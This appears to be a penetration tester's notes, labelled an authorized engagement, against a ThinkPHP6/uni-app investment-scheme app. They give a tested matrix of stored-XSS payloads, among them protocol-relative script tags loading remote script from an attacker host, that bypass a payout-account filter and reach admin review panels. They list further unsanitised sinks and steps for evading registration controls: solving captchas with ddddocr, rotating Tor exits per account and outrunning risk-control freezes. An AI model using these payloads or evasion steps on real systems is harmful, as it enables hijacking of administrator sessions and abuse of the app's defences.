# Verified matrix — ThinkPHP6 + uni-app 资金盘 app (2026-10, authorized engagement)

Target shape: uni-app client, AES-256-CBC body (`_enc`, key = sha256(SHARED_KEY)), JWT `userId`+`ver`, TP6.1.4 backend, admin panel on a sibling tenant.

## Filter matrix on `POST /api/user/addPayment` field `bank_account`

| payload | result |
|---|---|
| `A`*8 / 16 / 32 / 50 | PASS — length is not the limit |
| `<b>` | PASS |
| `<script>` | PASS |
| `<script src=x>` | PASS |
| `<script src=//HOST:8443/s>` | **PASS — the one that matters** |
| `<script src="//HOST:8443/s">` | PASS |
| `<script src=https://HOST:8443/s>` | FAIL (`添加失败`) |
| `<script src="https://HOST:8443/s">` | FAIL |
| `<script src=//HOST/s></script>` | FAIL |
| `<img src="https://HOST/s">` | PASS (img not filtered on scheme) |
| `<iframe src="https://HOST/s">` | FAIL |
| `<svg/onload=1>` | PASS |

Conclusion: substring filter on `https://` (script/iframe contexts) and on `</script>`; HTML tags themselves are allowed. Protocol-relative payloads execute because the panel is HTTPS.

## Other confirmed sinks (raw storage, read-back proven)
- `addAddress.address` — `<script src=//host/s>` stored; returned in `getAddresses.full_address`.
- `submitSurvey.area` / `.family_address` / `.description` — stored; `getSurveyStatus` echoes raw. `name` is format-validated (HTML → 500).
- `index/feedback.content` / `.contact` — unauthenticated write, no captcha, no rate limit.
- `register.device_id` — no validation, `注册成功`.
- `addPayment.bank_name` = bank whitelist, `real_name` = validated, `alipay` account = same filter as bank account.

## Masking behaviour
`getPayments` returns `bank_account` masked as `first4 + "****"` but also `bank_account_raw`; the DB column holds the raw payload. Admin panels that query the DB directly render raw → the payout account survives to the withdraw-review/user-detail view.

## Account-creation gate (same app)
- `/api/index/register`: needs `app_version:"3.5.0"` **and** `app_build:1003` (int) in the body — a version string alone returns "当前版本过低".
- Captcha: `/api/index/captcha` → `captchaId` + base64 PNG; ddddocr solved ~7/8.
- Per-network cap: rotate Tor exit per registration (`IsolateSOCKSAuth`, random SOCKS user).
- Risk control freezes fresh accounts within minutes (message: `当前账户处于冻结状态，请联系在线客服解冻`); the third same-pattern account froze before upload. Plant + submit KYC in the same session.

## Negative results worth not repeating
- 1049 protected actions swept with a low-priv token over GET **and** POST → only 14 self-scoped endpoints; no admin function reachable.
- Param BOLA (`user_id` / `uid` / `id` / `userId` / `member_id`) on 9 user endpoints → ignored, data strictly token-bound.
- All money functions (`product/add`, `signIn`, `transfer`) gated on `is_auth=1` (manual KYC review); `withdraw` checks the time window before balance and the server clock is not UTC+8.
